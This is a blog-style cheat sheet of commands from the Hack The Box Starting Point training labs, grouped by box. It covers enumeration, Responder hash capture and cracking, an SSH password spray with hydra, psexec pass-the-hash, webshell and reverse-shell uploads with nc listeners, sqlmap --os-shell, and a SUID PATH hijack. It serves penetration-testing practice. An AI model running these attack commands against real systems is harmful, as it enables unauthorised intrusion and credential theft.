---
title: "HTB Starting Point — Commands & Notes"
subtitle: "The commands I actually used across Tier 0–2"
date: 2026-12-16T09:00:00+01:00
description: "Quick reference from my Hack The Box Starting Point notes: enumeration, remote access, databases, Windows and privilege escalation commands, with links to each writeup."
tags: ["htb", "starting-point", "cheatsheet", "notes"]
aliases: ["/posts/starting-point-commands/"]
draft: false
---

These are the commands I actually used during the Hack The Box Starting Point track, pulled out of my writeups as a quick reference. Replace `<target>` with the box IP. Full context and output is in the individual writeups.

## Enumeration

```bash
nmap -sVC <target>
nmap -sV -p- -T4 <target> -oG all_ports.gnmap
gobuster dir -u http://<target>/ -w /usr/share/seclists/Discovery/Web-Content/common.txt -x php,html,txt
gobuster vhost -u http://<host> -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt --append-domain
```

Virtual host found? Add it to `/etc/hosts`:

```bash
echo "<target> ignition.htb" | sudo tee -a /etc/hosts
```

## Tier 0

### Explosion — unauthenticated RDP

```bash
xfreerdp3 /v:<target> /u:Administrator /cert:ignore /dynamic-resolution
```

[Writeup](/htb/explosion/)

### Mongod — MongoDB without auth

```bash
nmap -p 27017 --script mongodb-databases <target>
mongosh --host <target> --port 27017
```

Inside `mongosh`: `show dbs`, `use <db>`, `show collections`, `db.<collection>.find()`.

[Writeup](/htb/mongod/)

### Preignition — default web credentials

```bash
gobuster dir -u http://<target>/ -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt -x php,html,txt
```

The hidden login accepted `admin:admin`.

[Writeup](/htb/preignition/)

### Synced — anonymous rsync

```bash
rsync --list-only rsync://<target>/
rsync -av rsync://<target>/public/ ./loot/
```

[Writeup](/htb/synced/)

## Tier 1

### Responder — RFI, NTLMv2 capture, WinRM

```bash
sudo responder -I tun0
john --format=netntlmv2 --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
evil-winrm -i <target> -u Administrator -p <password>
```

[Writeup](/htb/responder/)

### Three — S3 bucket as web root

```bash
aws --endpoint=http://s3.thetoppers.htb s3 ls s3://thetoppers.htb
aws --endpoint=http://s3.thetoppers.htb s3 cp shell.php s3://thetoppers.htb/shell.php
nc -nvlp 4444
```

[Writeup](/htb/three/)

### Funnel — FTP leak, SSH spray, port forward

```bash
ftp -4 <target>
hydra -L names.txt -p '<password>' ssh://<target> -t 8 -W 2 -f -o hydra_hit.txt
ssh christine@<target>
ssh -L 5432:127.0.0.1:5432 christine@<target>
psql -h 127.0.0.1 -p 5432 -U christine -d postgres
```

[Writeup](/htb/funnel/)

### Bike — Handlebars SSTI

Probe with `{{7*7}}` in the e-mail field; `49` in the response means the template is being evaluated. The full sandbox-escape payload is in the writeup.

[Writeup](/htb/bike/)

### Ignition — virtual host and default admin login

```bash
echo "<target> ignition.htb" | sudo tee -a /etc/hosts
gobuster dir -u http://ignition.htb/ -w /usr/share/wordlists/dirb/common.txt
```

[Writeup](/htb/ignition/)

### Pennyworth — Jenkins Script Console

Set up a listener first:

```bash
nc -nvlp 4444
```

The Groovy reverse-shell payload is in the writeup.

[Writeup](/htb/pennyworth/)

### Tactics — SMB null session and psexec

```bash
smbclient -L //<target>/ -N
impacket-smbclient -no-pass guest@<target>
impacket-psexec Administrator@<target>
impacket-psexec -hashes :<NThash> Administrator@<target>
```

[Writeup](/htb/tactics/)

## Tier 2

### Vaccine — FTP backup, hashes, SQL injection, SSH

```bash
ftp -4 <target> -v -a
zip2john backup.zip > backup.hash
john --wordlist=/usr/share/wordlists/rockyou.txt backup.hash
unzip backup.zip
echo "2cb42f8734ea607eefed3b70af13bbd3" > admin_hash.txt
hashcat -m 0 admin_hash.txt /usr/share/wordlists/rockyou.txt
sqlmap -u "http://<target>/dashboard.php?search=test" --cookie="PHPSESSID=<session>" --os-shell --batch
ssh postgres@<target>
```

[Writeup](/htb/vaccine/)

### Oopsie — IDOR, upload, SUID PATH hijack

```bash
gobuster dir -u http://<target>/ -w /usr/share/wordlists/dirb/common.txt -x php,html,txt -t 50
cp /usr/share/webshells/php/php-reverse-shell.php .
nc -lvnp 4444
python3 -c 'import pty;pty.spawn("/bin/bash")'
cat db.php
su robert
cp /bin/bash /tmp/cat
export PATH=/tmp:$PATH
bugtracker
```

[Writeup](/htb/oopsie/)
